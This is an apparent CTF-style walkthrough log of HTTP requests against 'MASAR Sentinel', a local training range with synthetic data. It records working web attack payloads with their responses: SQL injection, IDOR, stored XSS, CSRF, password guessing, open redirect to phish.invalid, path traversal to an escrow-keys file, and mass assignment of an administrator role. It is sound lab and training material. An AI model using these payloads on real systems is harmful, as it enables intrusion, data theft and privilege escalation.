# Live HTTP walkthrough: range edition

Served with `flask serve` on 127.0.0.1:8808. Synthetic data only. Recorded 19/12/2026 00:41 UTC.

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: ad35a37ca6df49f5af91428d4e8e3e73

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-01 SQL injection probe

```http
GET /records?q=zz%27%29%29+OR+1%3D1+-- HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: a8736e1440f94d8ebaea49a9189a188c

…rds/4">Key ceremony schedule</a><br><span class="muted">Quarterly key ceremony. MASAR{V-01:b9477a265fb4}</span></td> <td><span class="tag">Open</span></td> <td>demo-admin</td> <td>2026-12-19 00:41</td></tr><tr><td><a href="/records/5">Vendor escrow access</a><br><span class="muted">Escrow contact sh…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDs…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: e9e74c296ee94605b87fe07537974691

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-02 object reference 3

```http
GET /records/3 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/; SameSite=Lax
X-Request-ID: b1a49413ec4e4fab920c54a633e5590b

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Service access review · MASAR Sentinel…
```

## V-02 object reference 4

```http
GET /records/4 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/; SameSite=Lax
X-Request-ID: 8859c6a5718243e8b783b2c1f69acc2e

…n class="tag">Open</span></header> <div class="body"><p>Quarterly key ceremony. MASAR{V-01:b9477a265fb4}</p></div> </section> <section class="panel span-6"><header><h2>Edit</h2></header> <div class="body"> <form class="form" method="post" action="/records/4"> <input type="hidden" name="_csrf" value=…
```

## V-02 object reference 5

```http
GET /records/5 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/; SameSite=Lax
X-Request-ID: b84d4c87feb843c59c5943bc269ec89c

…lass="tag">In review</span></header> <div class="body"><p>Escrow contact sheet. MASAR{V-02:7460b931e135}</p></div> </section> <section class="panel span-6"><header><h2>Edit</h2></header> <div class="body"> <form class="form" method="post" action="/records/5"> <input type="hidden" name="_csrf" value=…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: f128dfa6b4ab4a8ca8c3c475049c8800

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-03 store a script

```http
POST /records/new HTTP/1.1
_csrf=%3Ctoken%3E&title=Shift+notes&summary=%3Cscript%3Edocument.title%3Ddocument.cookie%3C%2Fscript%3E&state=Open
```

```http
HTTP/1.1 303
Location: /records/7
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzEE…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: d2f0bb009d6e4da59c22567140b5676e

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/records/7">/records/7</a>. If not, click the link. 
```

## V-03 open the record

```http
GET /records/7 HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: range_beacon=MASAR{V-…; Path=/; SameSite=Lax
X-Request-ID: 0caec3ab50fa48d8b200c50b1c30a655

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Shift notes · MASAR Sentinel</title> <…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: df31b790ad4b4575a6793452f13ac594

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-04 state change without the anti-forgery token

```http
POST /account HTTP/1.1
display_name=changed-by-forged-request
```

```http
HTTP/1.1 303
Location: /account
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzEE…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 69d4451542e54174afc6288c426e4458

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/account">/account</a>. If not, click the link. 
```

## V-05 guess 1

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=intern&password=spring2026
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 31b1a7ffa12e4d6e894d2a171157dc67

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-05 guess 15

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=intern&password=aqaba2026
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzDk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: b3ea324679614bc082130fc34a7f45fc

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-05 read the intern's records

```http
GET /records HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 60c3728b44614c639e5b816025618879

…="/records/6">Onboarding notes</a><br><span class="muted">First week checklist. MASAR{V-05:17b5da1e50b8}</span></td> <td><span class="tag">Open</span></td> <td>intern</td> <td>2026-12-19 00:41</td></tr> </tbody></table> </div> </main> <footer class="site">MASAR Sentinel 2.0.0 · Training range · © 20…
```

## V-06 demo-admin

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-admin&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: d0d573574d734646b5f76dce2a8c8145

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-06 no-such-user

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=no-such-user&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: a5452dc9c233480d846c48a8d7f70aa0

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-06 demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: 02adf7786fba4062aca1d69709620f69

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## V-06 ghost-account

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=ghost-account&password=not+the+password+at+all
```

```http
HTTP/1.1 401
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: a1505046874e4923b0ade3eb05da5d79

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Sign in · MASAR Sentinel</title> <link…
```

## Sign in as demo-analyst with next=https://phish.invalid/welcome

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E&next=https%3A%2F%2Fphish.invalid%2Fwelcome
```

```http
HTTP/1.1 303
Location: https://phish.invalid/welcome
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: aa4df70268454da08d07eba987510f9b

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="https://phish.invalid/welcome">https://phish.invalid/welcome</a>.…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzbs…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: d71efb326e09436bb46bee9b64879b7e

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-08 path traversal

```http
GET /documents/open?name=..%2Frestricted%2Fescrow-keys.txt HTTP/1.1
```

```http
HTTP/1.1 200
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: b3fdbdcec95d4921a9a72e60b6a38cf6

…rary</a></div> <pre class="document">Restricted: synthetic key escrow register. MASAR{V-08:31fafa1cfb86} </pre> </main> <footer class="site">MASAR Sentinel 2.0.0 · Training range · © 2026 Abdel Rahman Wasfi Fawwaz Aldhmour. All rights reserved.</footer> </body> </html>…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwNzLk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 3c0fd62e1d844906bf72f15999681982

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-10 malformed sort key

```http
GET /records?sort=title%27 HTTP/1.1
```

```http
HTTP/1.1 500
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
X-Request-ID: cb1f4f8e71564df38fd1b8a1e8156730

 <!doctype html> <html lang="en"> <head> <meta charset="utf-8"> <meta name="viewport" content="width=device-width, initial-scale=1"> <meta name="color-scheme" content="dark"> <title>Internal Server Error · MASAR Sentinel…
```

## Sign in as demo-analyst

```http
POST /login HTTP/1.1
_csrf=%3Ctoken%3E&username=demo-analyst&password=%3Csynthetic+password%3E
```

```http
HTTP/1.1 303
Location: /
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwVjDk…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: ead5c114c7e240f1bcce20a3ddb1334a

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link. 
```

## V-09 mass assignment of role

```http
POST /account HTTP/1.1
_csrf=%3Ctoken%3E&display_name=Omar+%28synthetic%29&role=administrator
```

```http
HTTP/1.1 303
Location: /account
Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'self'; font-src 'self'; img-src 'self' data:; form-action 'self'; frame-ancestors 'none'; base-uri 'n
Set-Cookie: masar_range=.eJwVjEs…; HttpOnly; Path=/; SameSite=Strict
X-Request-ID: 56f0511d1d264fb9b3ecb9feadad207b

<!doctype html> <html lang=en> <title>Redirecting...</title> <h1>Redirecting...</h1> <p>You should be redirected automatically to the target URL: <a href="/account">/account</a>. If not, click the link. 
```

